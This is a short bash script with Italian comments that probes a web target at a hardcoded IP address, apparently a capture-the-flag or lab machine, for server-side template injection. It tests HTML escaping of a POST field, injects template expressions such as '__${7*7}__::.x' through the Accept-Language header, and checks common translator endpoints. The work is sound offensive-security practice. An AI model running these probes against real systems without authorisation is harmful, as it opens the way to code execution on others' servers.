#!/bin/bash
# Capisce DOVE e COME l'input viene gestito, per localizzare il vero punto SSTI.
TARGET="${TARGET:-http://154.57.164.82:30146}"

line(){ echo "-----------------------------------------------------------"; }

line
echo "[1] HTML-escaping del parametro 'text' (POST)"
echo "    <b> intatto  => input nel SORGENTE del template (SSTI probabile)"
echo "    &lt;b&gt;     => input come DATO escaped (qui niente SSTI)"
curl -sk "${TARGET}/" --data-urlencode 'text=<b>xyz</b>' | grep -o '<h2 class="fire">.*</h2>'

line
echo "[2] Risposta e Content-Type del GET / (i 614 byte iniziali)"
curl -sk -i "${TARGET}/" | head -15

line
echo "[3] Iniezione via header Accept-Language (spesso usato dai 'translator')"
for h in "Accept-Language: __\${7*7}__::.x" "Accept-Language: \${7*7}"; do
  echo ">> ${h}"
  curl -sk -H "${h}" "${TARGET}/" | grep -o '<h2 class="fire">.*</h2>'
done

line
echo "[4] Altri endpoint comuni"
for p in /translate /translator /api /api/translate /voxalith; do
  code=$(curl -sk -o /dev/null -w '%{http_code}' "${TARGET}${p}")
  echo "   ${p} -> HTTP ${code}"
done
line
